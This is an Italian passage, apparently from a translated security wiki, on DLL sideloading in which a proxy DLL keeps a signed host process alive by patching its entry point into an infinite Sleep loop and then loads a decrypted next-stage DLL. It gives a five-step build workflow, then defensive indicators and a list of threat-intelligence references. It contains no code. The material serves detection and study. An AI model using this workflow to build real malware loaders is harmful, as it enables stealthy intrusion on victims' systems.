Alcune catene di sideloading di DLL includono **interventi di stabilizzazione** per mantenere in esecuzione l’host legittimo abbastanza a lungo da caricare correttamente le fasi successive, evitando che vada in crash dopo il caricamento della DLL dannosa.<sup>[[11]](#references)</sup>

Schema osservato
- Depositare un EXE attendibile accanto a una DLL dannosa che usa il nome di dipendenza previsto, ad esempio `version.dll`.
- La DLL dannosa **fa da proxy per tutte le esportazioni previste** inoltrandole alla DLL di sistema reale (ad esempio `%SystemRoot%\\System32\\version.dll`), così la risoluzione degli import riesce comunque e il processo host continua a funzionare.
- Dopo il caricamento, la DLL dannosa **modifica l’entry point dell’host** affinché il thread principale entri in un ciclo infinito di `Sleep`, invece di terminare o eseguire percorsi di codice che terminerebbero il processo.
- Un nuovo thread svolge il vero lavoro dannoso: decifra il nome o il percorso della DLL della fase successiva (RC4/XOR sono metodi comuni), quindi la avvia con `LoadLibrary`.

Perché è importante
- Il normale proxying delle DLL preserva la compatibilità delle API, ma non garantisce che l’host rimanga attivo abbastanza a lungo per le fasi successive.
- Mettere in attesa il thread principale con `Sleep(INFINITE)` è un modo semplice per mantenere residente il processo firmato mentre il loader esegue la decrittazione, la preparazione o l’inizializzazione della rete in un thread di lavoro.
- Cercare solo un `DllMain` sospetto non permette di individuare questo schema se il comportamento interessante si verifica dopo che il punto di ingresso dell’host è stato corretto e viene avviato un thread secondario.

Flusso di lavoro minimo
1. Copia l’EXE host firmato e determina quale DLL carica dalla directory locale.
2. Crea una DLL proxy che esporti le stesse funzioni e le inoltri alla DLL legittima.
3. In `DllMain(DLL_PROCESS_ATTACH)`, crea un thread di lavoro.
4. Da quel thread, modifica il punto di ingresso dell’host o la routine di avvio del thread principale affinché entri in un ciclo su `Sleep`.
5. Decritta il nome/la configurazione della DLL di fase successiva e chiama `LoadLibrary` oppure esegui il mapping manuale del payload.

Indicatori difensivi
- Processi firmati che caricano `version.dll` o librerie analoghe di uso comune dalla propria directory applicativa anziché da `System32`.
- Patch in memoria al punto di ingresso del processo poco dopo il caricamento dell’immagine, in particolare salti/chiamate reindirizzati a `Sleep`/`SleepEx`.
- Thread creati da una DLL proxy che chiamano subito `LoadLibrary` su una seconda DLL con nome decrittato.
- DLL proxy con esportazioni complete posizionate accanto agli eseguibili dei fornitori all’interno di directory di staging scrivibili, come `ProgramData`, `%TEMP%` o percorsi di archivi estratti.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Red Canary – Approfondimenti di intelligence: gennaio 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Escalation dei privilegi tramite TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - Assistente TPQM UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: dirottamento di DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL hijacking in Windows. Semplice esempio in C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore distribuisce nuovo malware che prende di mira l’Europa](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: quando il DLL hijacking incontra gli strumenti di assistenza di Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Monitoraggio processi Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Doppelgänger digitali: anatomia delle campagne di impersonificazione in evoluzione che distribuiscono Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Interessi convergenti: analisi dei cluster di minacce che prendono di mira un governo del Sud-est asiatico](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Dentro Ink Dragon: svelata la rete di relay e il funzionamento interno di un’operazione offensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La backdoor Chrysalis: un’analisi approfondita del toolkit di Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: catena ZipSlip → dirottamento di DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Monitoraggio delle campagne di spionaggio del gruppo APT iraniano Screening Serpens nel 2026](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – elemento `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – elemento `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – elemento `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – elemento `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – elemento `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – elemento `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Veloci e furiosi: le operazioni di Nimbus Manticore durante il conflitto iraniano](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Azioni delle attività](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 prende di mira i governi e le infrastrutture critiche del Sud-est asiatico](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Ricostruzione e rilevamento del dirottamento dell’ordine di ricerca delle DLL di Windows con Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Creazione di librerie native con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Esportazioni native con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Ordine di ricerca delle librerie a collegamento dinamico](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Formato PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Scoperta di una variante di SectopRAT incorporata in software legittimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Furto del LIGHTSHOW (parte uno)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operazione FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Framework di caricamento .NET basato su XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks dirotta il meccanismo di promozione del marchio di Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unit 42 – QUIC e Covert: nuovi RAT basati su HTTP/3 prendono di mira i governi del Sud-est asiatico](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
